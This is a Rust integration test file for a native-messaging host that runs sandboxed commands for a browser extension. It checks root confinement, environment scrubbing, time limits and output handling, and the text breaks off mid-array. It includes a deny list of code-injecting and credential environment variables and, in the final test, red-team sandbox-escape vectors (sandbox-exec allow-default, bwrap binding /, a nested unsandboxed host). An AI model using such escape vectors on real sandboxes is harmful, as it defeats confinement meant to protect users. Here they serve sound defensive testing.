//! stdio.rs — drives the built `wmlhost` binary over native messaging framing, the way the extension will: facts,
//! the verdict, the sandbox's denials, cancellation, time limits, held output read in ranges, the environment scrub.

use std::io::{Read, Write};
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdin, ChildStdout, Command, Stdio};
use std::time::Duration;

use base64::Engine;
use serde_json::{Value, json};
use sha2::Digest as _;

struct Host {
    /// The owner table's ledger directory, private to this test unless shared on purpose.
    state: Option<tempfile::TempDir>,
    child: Child,
    stdin: Option<ChildStdin>,
    stdout: ChildStdout,
    seq: u64,
    events: Vec<Value>,
}

impl Host {
    fn start() -> Host {
        Host::start_with_env(&[])
    }

    fn start_with_env(extra: &[(&str, &str)]) -> Host {
        let state = tempfile::tempdir().unwrap();
        let dir = state.path().join("owners");
        let mut h = Host::start_in(&dir, extra);
        h.state = Some(state);
        h
    }

    /// A host whose owner table lives in `dir`, which another host may share.
    fn start_in(dir: &Path, extra: &[(&str, &str)]) -> Host {
        let mut c = Command::new(env!("CARGO_BIN_EXE_wmlhost"));
        c.env("WMLHOST_STATE_DIR", dir);
        c.arg("chrome-extension://abcdefghijklmnopabcdefghijklmnop/")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::inherit());
        for (k, v) in extra {
            // A name written `-NAME` removes NAME from the child's environment instead of setting it.
            match k.strip_prefix('-') {
                Some(name) => c.env_remove(name),
                None => c.env(k, v),
            };
        }
        let mut child = c.spawn().expect("wmlhost starts");
        let stdin = child.stdin.take();
        let stdout = child.stdout.take().unwrap();
        Host { state: None, child, stdin, stdout, seq: 0, events: vec![] }
    }

    fn send(&mut self, v: &Value) {
        let b = serde_json::to_vec(v).unwrap();
        let w = self.stdin.as_mut().unwrap();
        w.write_all(&(b.len() as u32).to_ne_bytes()).unwrap();
        w.write_all(&b).unwrap();
        w.flush().unwrap();
    }

    fn recv(&mut self) -> Value {
        let mut len = [0u8; 4];
        self.stdout.read_exact(&mut len).expect("a frame from the host");
        let n = u32::from_ne_bytes(len) as usize;
        assert!(n <= 1024 * 1024, "the host sent a frame over Chrome's 1 MiB limit: {n}");
        let mut b = vec![0u8; n];
        self.stdout.read_exact(&mut b).unwrap();
        serde_json::from_slice(&b).unwrap()
    }

    /// One call; `done` events that arrive meanwhile are kept for `done`.
    fn call(&mut self, name: &str, args: Value) -> Result<Value, (String, String)> {
        self.seq += 1;
        let seq = self.seq;
        self.send(&json!({ "seq": seq, "call": name, "args": args }));
        loop {
            let m = self.recv();
            if m.get("event").is_some() {
                self.events.push(m);
                continue;
            }
            assert_eq!(m["seq"], json!(seq), "answers carry their seq");
            if let Some(e) = m.get("error") {
                return Err((e["code"].as_str().unwrap().into(), e["message"].as_str().unwrap_or("").into()));
            }
            return Ok(m["value"].clone());
        }
    }

    fn ok(&mut self, name: &str, args: Value) -> Value {
        self.call(name, args).unwrap_or_else(|e| panic!("{name} failed: {e:?}"))
    }

    fn done(&mut self, id: &str) -> Value {
        loop {
            if let Some(i) = self.events.iter().position(|e| e["id"] == json!(id)) {
                return self.events.remove(i);
            }
            let m = self.recv();
            assert!(m.get("event").is_some(), "unexpected answer while waiting for done: {m}");
            self.events.push(m);
        }
    }

    /// The `done` of call `id`, whose `start` was sent as `seq` and not waited for.
    fn done_after(&mut self, seq: u64, id: &str) -> Value {
        loop {
            let m = self.recv();
            if m.get("event").is_some() {
                self.events.push(m);
                continue;
            }
            assert_eq!((m["seq"].as_u64(), m.get("error")), (Some(seq), None), "{m}");
            return self.done(id);
        }
    }

    fn read_all(&mut self, stream: &Value) -> Vec<u8> {
        let ptr = stream["ptr"].as_str().expect("a pointer").to_string();
        let (mut out, mut off) = (Vec::new(), 0u64);
        loop {
            let r = self.ok("read", json!({ "ptr": ptr, "offset": off }));
            let b = base64::engine::general_purpose::STANDARD.decode(r["data"]["$bytes"].as_str().unwrap()).unwrap();
            off += b.len() as u64;
            out.extend(b);
            if r["eof"] == json!(true) {
                return out;
            }
        }
    }

    /// spawn + start + done, for calls that are expected to run.
    fn run(&mut self, args: Value) -> (Value, Value) {
        let facts = self.ok("spawn", args);
        let id = facts["id"].as_str().unwrap().to_string();
        self.ok("start", json!({ "id": id }));
        let d = self.done(&id);
        (facts, d)
    }

    fn sandbox_available(&mut self) -> bool {
        let h = self.ok("hello", json!({}));
        let avail = h["sandbox"]["available"] == json!(true);
        if cfg!(target_os = "macos") {
            assert!(avail, "Seatbelt must be available on macOS: {h}");
        } else if !avail {
            assert!(
                std::env::var("WMLHOST_REQUIRE_SANDBOX").as_deref() != Ok("1"),
                "WMLHOST_REQUIRE_SANDBOX set, but the sandbox is unavailable: {h}"
            );
            eprintln!("sandbox unavailable here, enforcement checks skipped: {}", h["sandbox"]);
        }
        avail
    }

    fn close(mut self) {
        drop(self.stdin.take());
        let _ = self.child.wait();
    }
}

fn root() -> (tempfile::TempDir, PathBuf) {
    let d = tempfile::tempdir().unwrap();
    let r = d.path().canonicalize().unwrap();
    (d, r)
}

fn text(b: &[u8]) -> String {
    String::from_utf8_lossy(b).into_owned()
}

// --- the protocol: facts first, nothing runs without start ---

#[test]
fn hello_names_the_host_and_its_sandbox() {
    let mut h = Host::start();
    let v = h.ok("hello", json!({}));
    assert_eq!(v["host"], "window-ml-host");
    assert_eq!(v["protocol"], 1);
    assert!(v["sandbox"]["kind"].is_string(), "{v}");
    h.close();
}

#[test]
fn spawn_before_configure_is_refused() {
    let mut h = Host::start();
    let e = h.call("spawn", json!({ "argv": ["true"], "cwd": "/tmp" })).unwrap_err();
    assert_eq!(e.0, "NotConfigured");
    h.close();
}

#[test]
fn git_status_in_a_repo_runs_and_its_output_is_a_pointer() {
    let (_d, r) = root();
    assert!(Command::new("git").args(["init", "-q"]).current_dir(&r).status().unwrap().success());
    std::fs::write(r.join("hello.txt"), "hi").unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (facts, d) = h.run(json!({ "argv": ["git", "status", "--short"], "cwd": r }));
    assert!(facts["program"]["path"].as_str().unwrap().ends_with("/git"), "{facts}");
    assert_eq!(facts["cwd"], json!({ "path": r, "inRoot": true }));
    assert_eq!(facts["effects"], "unknown");
    assert_eq!(d["code"], 0, "{d}");
    assert_eq!(d["ok"], true);
    assert!(d["stdout"]["ptr"].as_str().unwrap().starts_with("out:"));
    let out = h.read_all(&d["stdout"]);
    assert!(text(&out).contains("hello.txt"), "{}", text(&out));
    h.close();
}

#[test]
fn a_spawned_call_runs_only_on_start() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["touch", "marker"], "cwd": r }));
    std::thread::sleep(Duration::from_millis(300));
    assert!(!r.join("marker").exists(), "spawn alone must not run the program");
    h.ok("discard", json!({ "id": f["id"] }));
    assert_eq!(h.call("start", json!({ "id": f["id"] })).unwrap_err().0, "UnknownId");
    assert!(!r.join("marker").exists());
    h.close();
}

#[test]
fn a_call_starts_once() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
    h.ok("start", json!({ "id": f["id"] }));
    assert_eq!(h.call("start", json!({ "id": f["id"] })).unwrap_err().0, "UnknownId");
    h.done(f["id"].as_str().unwrap());
    h.close();
}

#[test]
fn reconfiguring_drops_pending_calls() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
    h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(h.call("start", json!({ "id": f["id"] })).unwrap_err().0, "UnknownId");
    h.close();
}

#[test]
fn malformed_messages_are_answered_not_fatal() {
    let mut h = Host::start();
    h.send(&json!({ "call": "hello" }));
    let m = h.recv();
    assert_eq!(m["error"]["code"], "BadRequest");
    assert_eq!(m["seq"], Value::Null);
    assert_eq!(h.call("nope", json!({})).unwrap_err().0, "BadRequest");
    assert_eq!(h.call("spawn", json!({ "argv": "git status", "cwd": "/" })).unwrap_err().0, "NotConfigured");
    h.ok("hello", json!({}));
    h.close();
}

// --- roots: cwd and path arguments ---

#[test]
fn a_root_must_be_an_absolute_directory_other_than_slash() {
    let mut h = Host::start();
    assert_eq!(h.call("configure", json!({ "roots": ["/"] })).unwrap_err().0, "BadRoot");
    assert_eq!(h.call("configure", json!({ "roots": ["rel"] })).unwrap_err().0, "BadRoot");
    assert_eq!(h.call("configure", json!({ "roots": [] })).unwrap_err().0, "BadRoot");
    h.close();
}

#[test]
fn a_cwd_outside_the_roots_is_refused() {
    let (_d, r) = root();
    let (_o, outside) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    for cwd in [outside.clone(), PathBuf::from("/"), r.join("missing"), r.join("..")] {
        let e = h.call("spawn", json!({ "argv": ["true"], "cwd": cwd })).unwrap_err();
        assert_eq!(e.0, "CwdOutsideRoots", "{}", cwd.display());
    }
    h.close();
}

#[test]
fn a_refused_cwd_says_why_only_where_that_leaks_nothing_outside_the_roots() {
    let (_d, r) = root();
    let (_o, outside) = root();
    std::fs::write(r.join("f"), "x").unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let msg = |h: &mut Host, cwd: &Path| {
        let e = h.call("spawn", json!({ "argv": ["true"], "cwd": cwd })).unwrap_err();
        assert_eq!(e.0, "CwdOutsideRoots", "{}", cwd.display());
        e.1
    };
    assert!(msg(&mut h, &r.join("missing")).contains("does not exist"));
    assert!(msg(&mut h, &r.join("f")).contains("is not a directory"));
    assert!(!msg(&mut h, &outside.join("missing")).contains("does not exist"));
    assert!(!msg(&mut h, &r.join("..").join("nope-sibling")).contains("does not exist"));
    // A link inside the root to a directory outside it must not make the outside answer.
    std::os::unix::fs::symlink(&outside, r.join("link")).unwrap();
    std::fs::write(outside.join("afile"), "x").unwrap();
    assert!(!msg(&mut h, &r.join("link").join("missing")).contains("does not exist"));
    std::os::unix::fs::symlink(outside.join("nothing-here"), r.join("dangle")).unwrap();
    assert!(!msg(&mut h, &r.join("dangle").join("x")).contains("does not exist"));
    // The generic text itself contains "is not a directory", so compare its tail.
    assert!(msg(&mut h, &r.join("link").join("afile")).ends_with("is not a directory inside a root"));
    assert!(!msg(&mut h, &r.join("missing").join("..").join("..").join("x")).contains("does not exist"));
    h.close();
}

#[test]
fn a_symlink_out_of_a_root_is_caught_as_cwd_and_as_a_path() {
    let (_d, r) = root();
    let (_o, outside) = root();
    std::os::unix::fs::symlink(&outside, r.join("escape")).unwrap();
    std::fs::write(outside.join("f"), "x").unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let e = h.call("spawn", json!({ "argv": ["true"], "cwd": r.join("escape") })).unwrap_err();
    assert_eq!(e.0, "CwdOutsideRoots");
    let f = h.ok(
        "spawn",
        json!({ "argv": ["cat", "escape/f", "--out=escape/new"], "cwd": r,
                "pathArgs": [{ "arg": 1 }, { "arg": 2, "split": "=" }] }),
    );
    let p = &f["paths"];
    assert_eq!(p[0]["path"], json!(outside.join("f")));
    assert_eq!(p[0]["inRoot"], false);
    assert_eq!(p[0]["exists"], true);
    assert_eq!(p[1]["given"], "escape/new");
    assert_eq!(p[1]["path"], json!(outside.join("new")));
    assert_eq!(p[1]["inRoot"], false);
    h.close();
}

#[test]
fn path_facts_flag_secrets_and_paths_in_the_root() {
    let (_d, r) = root();
    std::fs::write(r.join(".env"), "K=V").unwrap();
    std::fs::write(r.join("a.txt"), "x").unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f =
        h.ok("spawn", json!({ "argv": ["cat", ".env", "a.txt"], "cwd": r, "pathArgs": [{ "arg": 1 }, { "arg": 2 }] }));
    assert_eq!(f["paths"][0]["secret"], true);
    assert_eq!(f["paths"][0]["inRoot"], true);
    assert_eq!(f["paths"][1]["secret"], false);
    assert_eq!(f["paths"][1]["inRoot"], true);
    let e = h.call("spawn", json!({ "argv": ["cat"], "cwd": r, "pathArgs": [{ "arg": 0 }] })).unwrap_err();
    assert_eq!(e.0, "BadRequest", "argv[0] is never a path argument");
    h.close();
}

#[test]
fn a_program_not_on_path_or_a_container_call_is_refused() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(h.call("spawn", json!({ "argv": ["no-such-program-wml"], "cwd": r })).unwrap_err().0, "ProgramNotFound");
    assert_eq!(
        h.call("spawn", json!({ "argv": ["true"], "cwd": r, "mode": "container" })).unwrap_err().0,
        "Unsupported"
    );
    h.close();
}

// --- the environment ---

#[test]
fn the_child_sees_the_scrubbed_base_plus_the_calls_additions() {
    let (_d, r) = root();
    let mut h = Host::start_with_env(&[("WMLHOST_TEST_LEAK", "leaked"), ("AWS_SECRET_ACCESS_KEY", "leaked")]);
    h.ok("configure", json!({ "roots": [r] }));
    let (f, d) = h.run(json!({ "argv": ["env"], "cwd": r, "env": { "WML_ADDED": "yes" } }));
    assert_eq!(f["env"]["set"], json!(["WML_ADDED"]));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(!out.contains("leaked"), "{out}");
    assert!(out.contains("WML_ADDED=yes"));
    assert!(out.contains("GIT_TERMINAL_PROMPT=0"));
    h.close();
}

#[test]
fn env_names_that_run_code_are_refused_and_handles_are_unavailable() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    for n in [
        "PAGER",
        "GIT_EXTERNAL_DIFF",
        "LD_PRELOAD",
        "DYLD_INSERT_LIBRARIES",
        "GIT_CONFIG_COUNT",
        "PATH",
        "GH_TOKEN",
        "https_proxy",
        "SSL_CERT_FILE",
    ] {
        let e = h.call("spawn", json!({ "argv": ["true"], "cwd": r, "env": { n: "x" } })).unwrap_err();
        assert_eq!(e.0, "EnvRefused", "{n}");
    }
    let e = h
        .call("spawn", json!({ "argv": ["true"], "cwd": r, "env": { "API_TOKEN": { "$secret": "github" } } }))
        .unwrap_err();
    assert_eq!(e.0, "SecretUnavailable");
    h.close();
}

// --- cancel, time limit, the end of the session ---

#[test]
fn cancel_ends_a_sleeping_process() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["sleep", "30"], "cwd": r }));
    let id = f["id"].as_str().unwrap().to_string();
    h.ok("start", json!({ "id": id }));
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(h.ok("cancel", json!({ "id": id })), json!({ "signalled": true }));
    let d = h.done(&id);
    assert_eq!(d["cancelled"], true);
    assert_eq!(d["ok"], false);
    assert!(d["durationMs"].as_u64().unwrap() < 10_000, "{d}");
    assert_eq!(h.call("cancel", json!({ "id": id })).unwrap_err().0, "UnknownId");
    h.close();
}

#[test]
fn the_time_limit_ends_a_call() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["sleep", "30"], "cwd": r, "timeoutMs": 300 }));
    assert_eq!(d["timedOut"], true, "{d}");
    assert_eq!(d["signal"], "SIGTERM");
    h.close();
}

#[test]
fn a_call_s_background_children_end_with_it() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    // The shell exits at once, leaving a child that would write a marker later and holds stdout open meanwhile.
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "(sleep 2; touch late) & echo started"], "cwd": r }));
    assert_eq!(d["code"], 0);
    std::thread::sleep(Duration::from_millis(2500));
    assert!(!r.join("late").exists(), "the group was not killed with the call");
    h.close();
}

#[test]
fn closing_the_port_kills_running_calls() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["sh", "-c", "sleep 2; touch late"], "cwd": r }));
    h.ok("start", json!({ "id": f["id"] }));
    h.close();
    std::thread::sleep(Duration::from_millis(2500));
    assert!(!r.join("late").exists());
}

// --- held output ---

#[test]
fn output_over_one_mebibyte_is_read_in_ranges() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    // 3 MiB of a known pattern, through `head -c` of `yes`, so the bytes are checkable.
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "yes 0123456789abcdef | head -c 3145728"], "cwd": r }));
    assert_eq!(d["stdout"]["size"], 3_145_728);
    let out = h.read_all(&d["stdout"]);
    assert_eq!(out.len(), 3_145_728);
    assert!(out.chunks(17).take(1000).all(|c| c == b"0123456789abcdef\n"));
    use sha2::Digest;
    assert_eq!(d["stdout"]["sha256"], json!(hex::encode(sha2::Sha256::digest(&out))));
    let e = h.call("read", json!({ "ptr": "out:0000", "offset": 0 })).unwrap_err();
    assert_eq!(e.0, "UnknownPtr");
    h.ok("release", json!({ "ptr": d["stdout"]["ptr"] }));
    assert_eq!(h.call("read", json!({ "ptr": d["stdout"]["ptr"] })).unwrap_err().0, "UnknownPtr");
    h.close();
}

#[test]
fn the_output_cap_truncates_and_says_so() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "outputCap": 1000 }));
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "yes | head -c 100000"], "cwd": r }));
    assert_eq!(d["code"], 0, "the program was not blocked by the cap: {d}");
    assert_eq!(d["stdout"]["size"], 1000);
    assert_eq!(d["stdout"]["truncated"], true);
    h.close();
}

// --- peek: the latest output of a call that is still running ---

impl Host {
    /// spawn + start, returning the id once the call is running.
    fn begin(&mut self, argv: &[&str], cwd: &Path) -> String {
        let id = self.ok("spawn", json!({ "argv": argv, "cwd": cwd, "timeoutMs": 20_000 }))["id"]
            .as_str()
            .unwrap()
            .to_string();
        self.ok("start", json!({ "id": id }));
        id
    }

    /// Peeks until `stream`'s size reaches `size` (at most 5 s), returning that answer.
    fn peek_until(&mut self, id: &str, args: Value, stream: &str, size: u64) -> Value {
        let mut args = args;
        args["id"] = json!(id);
        for _ in 0..100 {
            let v = self.ok("peek", args.clone());
            if v[stream]["size"].as_u64() == Some(size) {
                return v;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        panic!("{stream} never reached {size} bytes");
    }
}

fn peek_bytes(v: &Value) -> Vec<u8> {
    base64::engine::general_purpose::STANDARD.decode(v["data"]["$bytes"].as_str().unwrap()).unwrap()
}

#[test]
fn hello_offers_peek() {
    let mut h = Host::start();
    assert_eq!(h.ok("hello", json!({}))["peek"], true);
    h.close();
}

#[test]
fn peek_shows_the_output_of_a_running_call() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let id = h.begin(&["sh", "-c", "printf first; sleep 5"], &r);
    let v = h.peek_until(&id, json!({}), "stdout", 5);
    assert_eq!(v["id"], json!(id));
    assert_eq!(peek_bytes(&v["stdout"]), b"first");
    assert_eq!(v["stdout"]["truncated"], false);
    assert_eq!(v["stderr"]["size"], 0);
    assert_eq!(v["stderr"]["truncated"], false);
    assert_eq!(peek_bytes(&v["stderr"]), b"");
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    h.close();
}

#[test]
fn bytes_bounds_the_tail_to_the_last_bytes() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    // 10000 bytes: 0..9 repeated per line, so the tail is recognisable.
    let id =
        h.begin(&["sh", "-c", "i=0; while [ $i -lt 1000 ]; do printf '012345678\\n'; i=$((i+1)); done; sleep 5"], &r);
    let v = h.peek_until(&id, json!({ "bytes": 100 }), "stdout", 10_000);
    assert_eq!(peek_bytes(&v["stdout"]), "012345678\n".repeat(10).into_bytes());
    // The default is 4096; a larger ask than the size returns it all.
    let v = h.peek_until(&id, json!({}), "stdout", 10_000);
    assert_eq!(peek_bytes(&v["stdout"]).len(), 4096);
    let v = h.ok("peek", json!({ "id": id, "bytes": 1_000_000 }));
    assert_eq!(peek_bytes(&v["stdout"]).len(), 10_000);
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    h.close();
}

#[test]
fn bytes_past_max_read_is_clamped_without_a_hint() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "outputCap": 2_000_000 }));
    let id = h.begin(&["sh", "-c", "head -c 700000 /dev/zero; sleep 5"], &r);
    let v = h.peek_until(&id, json!({ "bytes": 10_000_000 }), "stdout", 700_000);
    assert_eq!(peek_bytes(&v["stdout"]).len(), 512 * 1024, "clamped to MAX_READ");
    let mut keys: Vec<_> = v["stdout"].as_object().unwrap().keys().cloned().collect();
    keys.sort();
    assert_eq!(keys, ["data", "size", "truncated"], "no field says the ask was clamped");
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    h.close();
}

#[test]
fn both_streams_at_the_cap_share_one_budget_and_the_answer_still_fits_a_message() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "outputCap": 2_000_000 }));
    let id = h.begin(&["sh", "-c", "head -c 700000 /dev/zero; head -c 700000 /dev/zero >&2; sleep 5"], &r);
    h.peek_until(&id, json!({ "bytes": 1 }), "stderr", 700_000);
    // Each stream at 512 KiB would be ~1.4 MiB as base64, past the 1 MiB limit: the answer is the data, split.
    let v = h.ok("peek", json!({ "id": id, "bytes": 512 * 1024 }));
    let (o, e) = (peek_bytes(&v["stdout"]).len(), peek_bytes(&v["stderr"]).len());
    assert_eq!((o, e), (256 * 1024, 256 * 1024), "half each when both want more than half");
    assert_eq!((v["stdout"]["size"].as_u64(), v["stderr"]["size"].as_u64()), (Some(700_000), Some(700_000)));
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    h.close();
}

#[test]
fn a_short_stream_leaves_the_rest_of_the_budget_to_the_other() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "outputCap": 2_000_000 }));
    let id = h.begin(&["sh", "-c", "printf hello; head -c 700000 /dev/zero >&2; sleep 5"], &r);
    h.peek_until(&id, json!({ "bytes": 1 }), "stderr", 700_000);
    let v = h.ok("peek", json!({ "id": id, "bytes": 512 * 1024 }));
    assert_eq!(peek_bytes(&v["stdout"]), b"hello");
    assert_eq!(peek_bytes(&v["stderr"]).len(), 512 * 1024 - 5);
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    h.close();
}

#[test]
fn peek_past_the_output_cap_is_truncated_at_the_cap() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "outputCap": 1000 }));
    let id = h.begin(&["sh", "-c", "yes | head -c 100000; sleep 5"], &r);
    let v = h.peek_until(&id, json!({ "bytes": 10 }), "stdout", 1000);
    assert_eq!(v["stdout"]["truncated"], true);
    assert_eq!(peek_bytes(&v["stdout"]).len(), 10);
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    h.close();
}

#[test]
fn peek_answers_only_for_a_running_call() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(h.call("peek", json!({ "id": "c999" })).unwrap_err().0, "UnknownId");
    // Pending, not started.
    let pending = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }))["id"].as_str().unwrap().to_string();
    assert_eq!(h.call("peek", json!({ "id": pending })).unwrap_err().0, "UnknownId");
    h.ok("discard", json!({ "id": pending }));
    // Ended: `done` has been seen.
    let (f, _d) = h.run(json!({ "argv": ["echo", "hi"], "cwd": r }));
    let ended = f["id"].as_str().unwrap();
    assert_eq!(h.call("peek", json!({ "id": ended })).unwrap_err().0, "UnknownId");
    h.close();
}

#[test]
fn peek_refuses_a_bad_bytes() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let id = h.begin(&["sleep", "30"], &r);
    for bad in [json!(0), json!(-1), json!("x"), json!(1.5)] {
        let e = h.call("peek", json!({ "id": id, "bytes": bad })).unwrap_err();
        assert_eq!(e.0, "BadRequest", "bytes {bad}");
    }
    h.ok("peek", json!({ "id": id, "bytes": 1 }));
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    h.close();
}

#[test]
fn a_piped_first_stage_has_no_stdout_to_peek() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let ids = spawn_all(&mut h, &r, &[&["sh", "-c", "printf a >&2; sleep 5"], &["cat"]]);
    h.ok("pipe", json!({ "ids": ids }));
    let v = h.peek_until(&ids[0], json!({}), "stderr", 1);
    assert_eq!(v["stdout"], Value::Null);
    assert_eq!(peek_bytes(&v["stderr"]), b"a");
    let last = h.ok("peek", json!({ "id": ids[1] }));
    assert!(last["stdout"].is_object(), "the last stage's stdout is held: {last}");
    h.ok("cancel", json!({ "id": ids[0] }));
    h.done(&ids[0]);
    h.done(&ids[1]);
    h.close();
}

#[test]
fn another_connection_cannot_peek_at_this_ones_call() {
    let (_d, r) = root();
    let mut a = Host::start();
    let mut b = Host::start();
    a.ok("configure", json!({ "roots": [r] }));
    b.ok("configure", json!({ "roots": [r] }));
    let id = a.begin(&["sh", "-c", "printf mine; sleep 5"], &r);
    // The other session starts a call of its own, so an id of the same shape may exist there too.
    let other = b.begin(&["sleep", "5"], &r);
    let v = a.peek_until(&id, json!({}), "stdout", 4);
    assert_eq!(peek_bytes(&v["stdout"]), b"mine");
    if other != id {
        assert_eq!(b.call("peek", json!({ "id": id })).unwrap_err().0, "UnknownId");
    }
    let c = Host::start();
    let mut c = c;
    c.ok("configure", json!({ "roots": [r] }));
    assert_eq!(c.call("peek", json!({ "id": id })).unwrap_err().0, "UnknownId");
    for (h, i) in [(&mut a, &id), (&mut b, &other)] {
        h.ok("cancel", json!({ "id": i }));
        h.done(i);
    }
    a.close();
    b.close();
    c.close();
}

// --- the OS sandbox ---

#[test]
fn the_sandbox_confines_writes_to_the_roots() {
    let (_d, r) = root();
    let (_o, outside) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        let c = h.ok("configure", json!({ "roots": [r] }));
        assert_eq!(c["sandboxed"], false, "fails closed: reported, never silent");
        let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
        assert_eq!(f["sandboxed"], false);
        assert_eq!(f["placement"], "host-plain");
        return h.close();
    }
    let c = h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(c["sandboxed"], true);
    let (f, d) = h.run(json!({ "argv": ["touch", outside.join("pwned")], "cwd": r }));
    assert_eq!(f["placement"], "host-sandbox");
    assert_ne!(d["code"], 0, "{d}");
    assert!(!outside.join("pwned").exists(), "a write outside the roots got through");
    let (_, d) = h.run(json!({ "argv": ["touch", "inside"], "cwd": r }));
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    assert!(r.join("inside").exists());
    // $TMPDIR is the call's own and writable
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "echo x > \"$TMPDIR/t\" && cat \"$TMPDIR/t\""], "cwd": r }));
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    h.close();
}

#[test]
fn a_confined_call_that_runs_wmlhost_or_a_sandbox_tool_reaches_no_withheld_path() {
    // The call may exec any program, `wmlhost` and the sandbox tools included. None of them may widen what the
    // call's own sandbox withholds: the host's profile refuses a second `sandbox_apply`, Landlock and bubblewrap only
    // narrow, and a second host's call is the confined host's child. Found by the red-team session (2026-10-22).
    // Which vectors reach their write: macOS the second host and `install` (`sandbox-exec` dies in `sandbox_apply`,
    // `exec-under` is Linux-only, there is no `bwrap`); Linux all but `sandbox-exec`, which is absent.
    let (_d, r) = root();
    let (_o, outside) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    // Positive control: the confinement holds both ways, so the vectors below cannot pass vacuously.
    let (_, d) = h.run(json!({ "argv": ["touch", "inside"], "cwd": r }));
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    let (_, d) = h.run(json!({ "argv": ["touch", outside.join("pwned-ctl")], "cwd": r }));
    assert_ne!(d["code"], 0, "{d}");
    let wml = env!("CARGO_BIN_EXE_wmlhost");
    let o = outside.display();
    // A second host inside the call, told the outside is a root and not to sandbox: its frames, written ahead, one
    // file each. The host answers concurrently, so each is sent only once the previous answer is out (`w` waits on
    // the output, never on wall time); stdin stays open until `done` is. Its first spawn is `c1`.
    for (seq, call, args) in [
        (1, "hello", json!({})),
        (2, "configure", json!({ "roots": [r, outside], "sandbox": false })),
        (3, "spawn", json!({ "argv": ["touch", outside.join("pwned-v3")], "cwd": outside })),
        (4, "start", json!({ "id": "c1" })),
    ] {
        let b = serde_json::to_vec(&json!({ "seq": seq, "call": call, "args": args })).unwrap();
        std::fs::write(r.join(format!("f{seq}")), [&(b.len() as u32).to_ne_bytes()[..], &b].concat()).unwrap();
    }
    let ruleset = format!(r#"{{"abi":1,"exec":[],"writeEdit":[],"writeFiles":[],"writeTrees":["{o}"]}}"#);
    let vectors = [
        format!("/usr/bin/sandbox-exec -p '(version 1)(allow default)' touch {o}/pwned-v1"),
        format!("{wml} exec-under '{ruleset}' -- touch {o}/pwned-v2"),
        format!(
            "w() {{ i=0; until grep -aq \"$1\" second.out || [ $i -ge 600 ]; do sleep 0.1; i=$((i+1)); done; }}; \
             : > second.out; (cat f1; w '\"seq\":1'; cat f2; w '\"seq\":2'; cat f3; w '\"seq\":3'; cat f4; \
             w '\"event\":\"done\"') | WMLHOST_STATE_DIR=\"$TMPDIR/owners\" {wml} \
             chrome-extension://abcdefghijklmnopabcdefghijklmnop/ > second.out"
        ),
        format!("bwrap --bind / / touch {o}/pwned-v4"),
